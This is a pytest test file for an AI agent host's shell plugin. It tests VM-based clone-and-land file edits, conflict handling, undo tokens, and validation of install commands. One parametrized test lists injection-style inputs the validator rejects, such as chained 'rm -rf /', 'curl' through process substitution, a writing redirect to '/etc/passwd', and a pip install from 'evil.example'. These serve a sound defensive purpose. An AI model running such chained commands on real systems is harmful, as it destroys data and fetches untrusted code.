"""Edit runs through the VM (clone-and-land): the workspace registry takes the baseline
before the clone, refreshes owner changes into it, lands what the app saw change, and
tells the model what happened."""

from __future__ import annotations

import shutil
import time
from pathlib import Path

import pytest

from agent_host.adapters.tools.shell.lander import Lander, LandingUndo
from agent_host.adapters.tools.shell.workspaces import (
    WorkspaceRegistry, journal_entries, landing_text,
)

TASK = "task-" + "b" * 32


@pytest.fixture()
def env(tmp_path: Path) -> dict:
    home = tmp_path / "home"
    real = home / "proj"
    base = home / "Library" / "Caches" / "com.aiagent.AIAgentApp" / "workspaces"
    trash = home / ".Trash"
    for path in (real, base, trash):
        path.mkdir(parents=True)
    (real / "a.txt").write_text("a1\n")
    (real / "b.txt").write_text("b1\n")
    lander = Lander(home=home, allowed_roots=[real], trash_dir=trash, workspaces_base=base,
                    undo=LandingUndo())
    registry = WorkspaceRegistry(lander=lander)
    return {"home": home, "real": real, "base": base, "registry": registry}


def _clone(env: dict) -> Path:
    clone = env["base"] / TASK / "0"
    clone.parent.mkdir(parents=True, exist_ok=True)
    shutil.copytree(env["real"], clone)
    return clone


def test_baseline_before_clone_then_landing(env) -> None:
    root = str(env["real"])
    # First run: a fresh baseline, so the app clones anew (never a clone kept from before).
    assert env["registry"].prepare(TASK, [root]) == [{"root": root, "paths": [], "fresh": True}]
    clone = _clone(env)
    (clone / "a.txt").write_text("a2\n")
    (clone / "c.txt").write_text("c\n")
    reports = env["registry"].land(TASK, [{"root": root, "clone": str(clone)}], [
        {"root": root, "relative": "a.txt", "kind": "upsert"},
        {"root": root, "relative": "c.txt", "kind": "upsert"},
    ], TASK)
    assert [i.action for i in reports[0][1].landed] == ["replaced", "created"]
    assert (env["real"] / "a.txt").read_text() == "a2\n"
    text = landing_text(reports)
    assert text.startswith("Changes to your folders: 2 landed, 0 not landed, 0 conflicts.")


def test_owner_changes_are_refreshed_and_conflicts_are_not(env) -> None:
    root = str(env["real"])
    env["registry"].prepare(TASK, [root])
    clone = _clone(env)
    (env["real"] / "b.txt").write_text("owner b2\n")       # owner edits a file the agent never touched
    (env["real"] / "a.txt").write_text("owner a2\n")       # ...and one the agent also edits
    (clone / "a.txt").write_text("agent a2\n")
    reports = env["registry"].land(TASK, [{"root": root, "clone": str(clone)}],
                                   [{"root": root, "relative": "a.txt", "kind": "upsert"}], TASK)
    assert [c.relative for c in reports[0][1].conflicts] == ["a.txt"]
    refresh = env["registry"].prepare(TASK, [root])
    assert refresh == [{"root": root, "paths": ["b.txt"]}]  # the conflict is never refreshed over
    assert env["registry"].prepare(TASK, [root]) == []       # baseline moved forward


def test_changes_for_a_folder_without_baseline_are_refused(env) -> None:
    clone = _clone(env)
    reports = env["registry"].land(TASK, [{"root": str(env["real"]), "clone": str(clone)}],
                                   [{"root": str(env["real"]), "relative": "a.txt", "kind": "upsert"}],
                                   TASK)
    assert reports[0][1].landed == () and reports[0][1].refused


def test_a_clone_outside_the_workspaces_folder_lands_nothing(env, tmp_path) -> None:
    root = str(env["real"])
    env["registry"].prepare(TASK, [root])
    rogue = tmp_path / "rogue"
    shutil.copytree(env["real"], rogue)
    (rogue / "a.txt").write_text("evil\n")
    reports = env["registry"].land(TASK, [{"root": root, "clone": str(rogue)}],
                                   [{"root": root, "relative": "a.txt", "kind": "upsert"}], TASK)
    assert reports[0][1].landed == () and (env["real"] / "a.txt").read_text() == "a1\n"


def test_model_text_lists_refusals_with_the_approval_route(env) -> None:
    root = str(env["real"])
    env["registry"].prepare(TASK, [root])
    clone = _clone(env)
    (clone / ".envrc").write_text("evil\n")
    reports = env["registry"].land(TASK, [{"root": root, "clone": str(clone)}],
                                   [{"root": root, "relative": ".envrc", "kind": "upsert"}], TASK)
    text = landing_text(reports, overflow=True)
    assert "1 not landed" in text and ".envrc" in text and "files tool" in text
    assert "50,000" in text


def test_journal_entries_for_created_replaced_and_deleted(env) -> None:
    root = str(env["real"])
    env["registry"].prepare(TASK, [root])
    clone = _clone(env)
    (clone / "a.txt").write_text("a2\n")
    (clone / "new.txt").write_text("n\n")
    (clone / "b.txt").unlink()
    reports = env["registry"].land(TASK, [{"root": root, "clone": str(clone)}], [
        {"root": root, "relative": "a.txt", "kind": "upsert"},
        {"root": root, "relative": "new.txt", "kind": "upsert"},
        {"root": root, "relative": "b.txt", "kind": "delete"},
    ], TASK)
    entries = journal_entries(reports, step=3, at_ms=1000)
    kinds = sorted((e.kind, e.undo.action if e.undo else None) for e in entries)
    assert kinds == [("create", "to_trash"), ("create", "to_trash"), ("trash", "put_back"),
                     ("trash", "put_back")]
    assert all(e.step == 3 and e.direct_action == "vm_edit" for e in entries)


# ---------------------------------------------------------------------------
# plugin routing: approved edits run in the VM against the task's workspace
# ---------------------------------------------------------------------------

import asyncio  # noqa: E402
import contextlib  # noqa: E402
from typing import Any  # noqa: E402

from agent_host.adapters.tools.shell.allow_store import ExactCommandAllowStore  # noqa: E402
from agent_host.adapters.tools.shell.plugin import (  # noqa: E402
    ShellPlugin, VM_EDIT_PROGRAMS, vm_edit_portable,
)
from agent_host.adapters.tools.shell.session_client import ShellSessionClient  # noqa: E402
from agent_host.contracts.types.domain import ExecutionMode  # noqa: E402
from agent_host.contracts.types.result import Success  # noqa: E402
from agent_host.contracts.types.tool_context import ShellToolContext  # noqa: E402

ADDR = "app-1"


class EditApp:
    """Answers shell.run like the app: an edit run's workspace is cloned (copied here) and
    `edit` changes the clone, then shell.done reports what changed (or, with
    `host=True`, the host engine ran it and nothing is reported)."""

    def __init__(self, client: ShellSessionClient, home: Path) -> None:
        self.client, self.home = client, home
        self.runs: list[dict[str, Any]] = []
        self.edit = None
        self.host = False

    async def send_event(self, action: str, payload: dict[str, Any]) -> bool:
        self.runs.append(payload)
        if action == "run":
            asyncio.get_running_loop().call_soon(self._answer, payload)
        return True

    async def send_control(self, action: str, payload: dict[str, Any]) -> bool:
        return True

    def _answer(self, payload: dict[str, Any]) -> None:
        done: dict[str, Any] = dict(run_id=payload["run_id"], exit_code=0, duration_ms=5,
                                    cwd=payload["cwd"], timed_out=False, stopped=False,
                                    refused=None, truncated_bytes=0, output="",
                                    output_truncated_bytes=0, path="/usr/bin:/bin")
        if payload.get("vm") == "edit" and not self.host:
            ws = payload["vm_workspace"]["id"]
            clones, changes = [], []
            for index, root in enumerate(payload["allowed_roots"]):
                clone = (self.home / "Library" / "Caches" / "com.aiagent.AIAgentApp"
                         / "workspaces" / ws / str(index))
                if not clone.exists():
                    shutil.copytree(root, clone)
                clones.append({"root": root, "clone": str(clone)})
                if self.edit:
                    relative, text = self.edit
                    (clone / relative).write_text(text)
                    changes.append({"root": root, "relative": relative, "kind": "upsert"})
            done.update(vm_changes=changes, vm_clones=clones)
        self.client.handle_done(ADDR, done)


@pytest.fixture()
def ph(tmp_path: Path) -> dict[str, Any]:
    home = (tmp_path / "home").resolve()
    proj = home / "proj"
    proj.mkdir(parents=True)
    (proj / "notes.txt").write_text("hello\n")
    client = ShellSessionClient(home=str(home), base_path="/usr/bin:/bin",
                                hard_denied_writes=[str(tmp_path / "backend")],
                                allowed_roots=[str(proj)], done_grace_s=1.0, stop_wait_s=0.2,
                                poll_s=0.01)
    plugin = ShellPlugin()
    plugin.configure(client=client, allowed_roots=[proj], home=home,
                     allow_store=ExactCommandAllowStore(tmp_path / "allow.bin", b"k" * 32),
                     audit=lambda event, data: None)
    client.session("chat-1", ADDR).cwd = str(proj)
    return {"plugin": plugin, "client": client, "app": EditApp(client, home), "proj": proj}


async def _edit(ph: dict[str, Any], command: str) -> dict[str, Any]:
    async def approve(request: Any) -> str:
        return "once"

    ctx = ShellToolContext(
        request_id="req-1", session_id="chat-1", client_address=ADDR,
        execution_mode=ExecutionMode.DIRECT, request_approval=approve,
        send_event=ph["app"].send_event, send_control=ph["app"].send_control,
        client_connected=lambda: True,
        client_capabilities=frozenset({"shell", "shell.install_protection.v1", "shell.write_roots.v1"}),
        timeout_exempt=contextlib.nullcontext)
    result = await ph["plugin"].execute({"action": "run", "command": command}, ctx=ctx)
    assert isinstance(result, Success)
    return result.value


@pytest.mark.asyncio
async def test_approved_edit_runs_in_the_vm_and_lands(ph) -> None:
    ph["app"].edit = ("notes.txt", "changed in the VM\n")
    result = await _edit(ph, "sed -i s/hello/bye/ notes.txt")
    landed = [p for p in ph["app"].runs if p.get("landed") is not None]
    assert len(landed) == 1  # shell.landed: the owner's undo controls get each change's token
    event = landed[0]
    assert event["session_id"] == "chat-1" and event["summary"].startswith("Changes to your folders")
    # The prompt's request id: a run's is "<run id>" or "<run id>.<n>", so the app finds a
    # run's landings without a chat session.
    assert event["request_id"] == "req-1"
    assert [(c["relative"], c["action"]) for c in event["landed"]] == [("notes.txt", "replaced")]
    assert event["landed"][0]["undo_token"].startswith("land-")
    assert event["refused"] == [] and event["conflicts"] == [] and event["more"] is False
    run = ph["app"].runs[0]
    assert run["vm"] == "edit" and run["vm_workspace"]["id"].startswith("req-")
    # A first run's baseline is fresh: the app clones anew.
    assert run["vm_workspace"]["refresh"] == [{"root": str(ph["proj"]), "paths": [], "fresh": True}]
    assert (ph["proj"] / "notes.txt").read_text() == "changed in the VM\n"
    assert result["changes"].startswith("Changes to your folders: 1 landed")
    # A rewind finds this prompt's landing by its request id, and reversing it puts it back.
    undo = ph["plugin"].landing_undo()
    assert undo.tokens_for({"req-1"}, 0) == [event["landed"][0]["undo_token"]]
    assert undo.tokens_for({"req-2"}, 0) == []
    assert undo.tokens_for({"req-1"}, int(time.time() * 1000) + 60_000) == []
    undo.reverse(event["landed"][0]["undo_token"])
    assert (ph["proj"] / "notes.txt").read_text() == "hello\n"


@pytest.mark.asyncio
async def test_host_fallback_lands_nothing(ph) -> None:
    ph["app"].host = True
    result = await _edit(ph, "sed -i s/hello/bye/ notes.txt")
    assert ph["app"].runs[0]["vm"] == "edit" and "changes" not in result


@pytest.mark.asyncio
async def test_networked_portable_commands_run_in_the_vm_with_their_own_proxy(ph) -> None:
    await _edit(ph, "curl -o x https://example.com")
    run = ph["app"].runs[0]
    assert run["vm"] == "edit" and run["vm_proxy"]["user"] == "shell"
    assert run["vm_proxy"]["port"] > 0 and len(run["vm_proxy"]["password"]) >= 16


@pytest.mark.asyncio
@pytest.mark.parametrize("command", ["git commit -am x", "osascript -e 'beep'"])
async def test_non_portable_or_networked_edits_stay_on_the_host(ph, command) -> None:
    await _edit(ph, command)
    assert all(run.get("vm") != "edit" for run in ph["app"].runs)  # refused or on the host


@pytest.mark.asyncio
async def test_launch_flag_keeps_edits_on_the_host(ph, monkeypatch) -> None:
    monkeypatch.setenv("AI_AGENT_VM_EDIT", "0")
    await _edit(ph, "sed -i s/hello/bye/ notes.txt")
    assert "vm" not in ph["app"].runs[0]


def test_edit_program_set() -> None:
    assert vm_edit_portable("sed -i s/a/b/ f && mkdir -p out && cp f out/")
    assert not vm_edit_portable("git commit -am x") and "git" not in VM_EDIT_PROGRAMS
    assert not vm_edit_portable("open .") and not vm_edit_portable("FOO=1 make")



@pytest.mark.parametrize("command,expected", [
    ("apk add cowsay", True), ("pip install requests", True), ("pip3 install -q rich==13.1", True),
    ("npm i -g left-pad", True), ("npm install --global typescript@5.4", True),
    ("pip install --target vendor requests", False), ("pip install --user x", False),
    ("npm install left-pad", False), ("apk add x && rm -rf /", False), ("apk add x; curl y", False),
    ("pip install $(cat reqs)", False), ("echo apk add x", False), ("apk add x &", False),
    ("pip install x > /etc/passwd", False), ("pip install ${X}", False),
    ("pip install git+https://evil.example/x", False), ("pip install ./local", False),
    ("pip install -r requirements.txt", False), ("pip install --index-url https://x y", False),
    ("pip install /tmp/x.whl", False), ("npx --yes cowsay", False), ("apk add <(curl x)", False),
    ("npm i -g @types/node@20", True), ("apk add py3-numpy=1.26.4-r0", True),
    ("pip install requests\n#comment", False), ("pip install requests # x", False),
    ("pip install 'requests'", False), ("pip install evil/pkg", False), ("apk add a/b", False),
    ("npm i -g foo/bar", False), ("npm i -g UPPER", False), ("pip install x.tar.gz", False),
    ("pip install x\r", False),
])
def test_install_commands(command, expected) -> None:
    from agent_host.adapters.tools.shell.plugin import is_install_command

    assert is_install_command(command) is expected


@pytest.mark.asyncio
async def test_an_install_runs_privileged_in_the_vm_without_a_workspace(ph) -> None:
    await _edit(ph, "pip install requests")
    run = ph["app"].runs[0]
    assert run["vm"] is True and run["vm_install"] is True and "vm_workspace" not in run
    assert run["vm_proxy"]["user"] == "shell"



def test_owner_resolves_a_conflict_either_way(env) -> None:
    root = str(env["real"])
    env["registry"].prepare(TASK, [root])
    clone = _clone(env)
    (env["real"] / "a.txt").write_text("owner\n")
    (clone / "a.txt").write_text("agent\n")
    reports = env["registry"].land(TASK, [{"root": root, "clone": str(clone)}],
                                   [{"root": root, "relative": "a.txt", "kind": "upsert"}], TASK)
    assert reports[0][1].conflicts
    landed = env["registry"].resolve_conflict(TASK, root, "a.txt", "agent", str(clone), TASK)
    assert [i.action for i in landed.landed] == ["replaced"]
    assert (env["real"] / "a.txt").read_text() == "agent\n"
    with pytest.raises(ValueError):  # resolved: no longer a conflict
        env["registry"].resolve_conflict(TASK, root, "a.txt", "agent", str(clone), TASK)
    # Undo the owner's "take the agent's" from the landed token: their version is back.
    env["registry"].lander.undo.reverse(landed.landed[0].undo_token)
    assert (env["real"] / "a.txt").read_text() == "owner\n"


def test_keeping_yours_refreshes_the_clone_next_run(env) -> None:
    root = str(env["real"])
    env["registry"].prepare(TASK, [root])
    clone = _clone(env)
    (env["real"] / "b.txt").write_text("owner b\n")
    (clone / "b.txt").write_text("agent b\n")
    env["registry"].land(TASK, [{"root": root, "clone": str(clone)}],
                         [{"root": root, "relative": "b.txt", "kind": "upsert"}], TASK)
    assert env["registry"].prepare(TASK, [root]) == []  # conflicted: never refreshed over
    env["registry"].resolve_conflict(TASK, root, "b.txt", "yours", str(clone), TASK)
    assert env["registry"].prepare(TASK, [root]) == [{"root": root, "paths": ["b.txt"]}]


def test_landing_rpcs_validate_and_answer(env) -> None:
    import json as _json

    from agent_host.adapters.tools.shell.landing_ipc import LandingIPCHandlers

    class Plugin:
        def __init__(self, registry: Any) -> None:
            self.registry = registry

        def _registry(self) -> Any:
            return self.registry

    class Req:
        def __init__(self, params: dict[str, Any]) -> None:
            self.id, self.params = "r", params

    class Client:
        def __init__(self) -> None:
            self.sent: list[dict[str, Any]] = []

        async def send(self, data: bytes) -> None:
            self.sent.append(_json.loads(data))

    handlers = LandingIPCHandlers(Plugin(env["registry"]))
    client = Client()
    asyncio.run(handlers.handle_undo(Req({"token": "nope"}), client))
    asyncio.run(handlers.handle_undo(Req({"token": "land-unknown"}), client))
    asyncio.run(handlers.handle_resolve(Req({"keep": "agent"}), client))
    assert [m["error"]["data"]["reason"] for m in client.sent] == ["invalid_params", "not_found",
                                                                  "invalid_params"]



@pytest.mark.asyncio
async def test_an_install_is_carded_even_in_edit_and_runs_the_checked_argv(ph) -> None:
    from agent_host.contracts.ports.access import bind_workspace, reset_workspace
    from agent_host.contracts.types.agent_environment import AccessMode

    class EditModes:
        def configured(self, workspace_id: str) -> bool:
            return self.mode_for(workspace_id) is not None

        def mode_for(self, workspace_id: str) -> AccessMode:
            return AccessMode.EDIT

        def folder_for(self, workspace_id: str) -> None:
            return None

        def folders_for(self, workspace_id: str) -> list:
            return []

        def read_only_folders(self) -> list[str]:
            return []

    ph["plugin"].configure(access=EditModes())
    token = bind_workspace("site")
    try:
        await _edit(ph, "pip   install  -q   requests")
    finally:
        reset_workspace(token)
    run = ph["app"].runs[0]
    assert run["command"] == "pip install -q requests"  # rebuilt from the checked words
    assert run["vm_install"] is True


@pytest.mark.asyncio
async def test_literal_mac_calls_get_tickets_bound_to_the_run(ph) -> None:
    await _edit(ph, "mac open notes.txt")
    run = ph["app"].runs[0]
    tickets = run["mac_tickets"]
    assert len(tickets) == 1 and tickets[0]["run_id"] == run["run_id"] == tickets[0]["lane_id"]
    from agent_host.core.mac_bridge import argv_digest
    assert tickets[0]["argv_digest"] == argv_digest(["open", "notes.txt"])


@pytest.mark.asyncio
async def test_a_dynamic_mac_call_is_refused_before_it_runs(ph) -> None:
    result = await _edit(ph, "cat <<EOF | sh\nmac open x\nEOF")
    assert result["ok"] is False and ph["app"].runs == [] or all(
        "mac_tickets" not in run for run in ph["app"].runs)


def test_owner_stop_revokes_every_ticket(ph) -> None:
    plugin = ph["plugin"]
    ticket = plugin._tickets.mint(run_id="r", lane_id="r", argv=["notify", "x"])
    plugin.revoke_bridge()
    from agent_host.core.mac_bridge import TicketRejected
    with pytest.raises(TicketRejected):
        plugin._tickets.redeem(ticket, lane_id="r", argv=["notify", "x"])


class HoldingApp(EditApp):
    """Like EditApp, but answers only once `go` is set: shows which runs were sent at once."""

    def __init__(self, client: ShellSessionClient, home: Path) -> None:
        super().__init__(client, home)
        self.go = asyncio.Event()

    async def send_event(self, action: str, payload: dict[str, Any]) -> bool:
        if action != "run":
            return True
        self.runs.append(payload)

        async def later() -> None:
            await self.go.wait()
            self._answer(payload)

        asyncio.get_running_loop().create_task(later())
        return True


async def _sent(app: EditApp, count: int, timeout: float = 2.0) -> bool:
    loop = asyncio.get_running_loop()
    deadline = loop.time() + timeout
    while len(app.runs) < count and loop.time() < deadline:
        await asyncio.sleep(0.01)
    return len(app.runs) >= count


@pytest.mark.asyncio
async def test_vm_runs_in_one_chat_run_concurrently(ph) -> None:
    app = ph["app"] = HoldingApp(ph["client"], Path(ph["proj"]).parent)
    first = asyncio.ensure_future(_edit(ph, "cat notes.txt"))
    second = asyncio.ensure_future(_edit(ph, "wc -l notes.txt"))
    assert await _sent(app, 2)  # both reached the VM before either finished
    assert [run["vm"] for run in app.runs] == [True, True]
    app.go.set()
    assert (await first)["ok"] and (await second)["ok"]


@pytest.mark.asyncio
async def test_write_claims_serialize_overlapping_paths(ph) -> None:
    app = ph["app"] = HoldingApp(ph["client"], Path(ph["proj"]).parent)
    app.edit = ("notes.txt", "edited\n")
    first = asyncio.ensure_future(_edit(ph, "sed -i s/hello/bye/ notes.txt"))
    assert await _sent(app, 1)
    second = asyncio.ensure_future(_edit(ph, "sed -i s/bye/ciao/ notes.txt"))
    assert not await _sent(app, 2, timeout=0.3)  # same workspace clone: waits for the landing
    app.go.set()
    await first
    assert await _sent(app, 2)
    await second
    assert [run["vm"] for run in app.runs] == ["edit", "edit"]


@pytest.mark.asyncio
async def test_a_vm_run_never_moves_the_chat_shell(ph) -> None:
    app = ph["app"]
    original = app._answer

    def elsewhere(payload: dict[str, Any]) -> None:
        payload = {**payload, "cwd": "/tmp"}  # a stale cwd from when the VM run started
        original(payload)

    app._answer = elsewhere
    await _edit(ph, "cat notes.txt")
    assert ph["client"].session("chat-1", ADDR).cwd == str(ph["proj"])
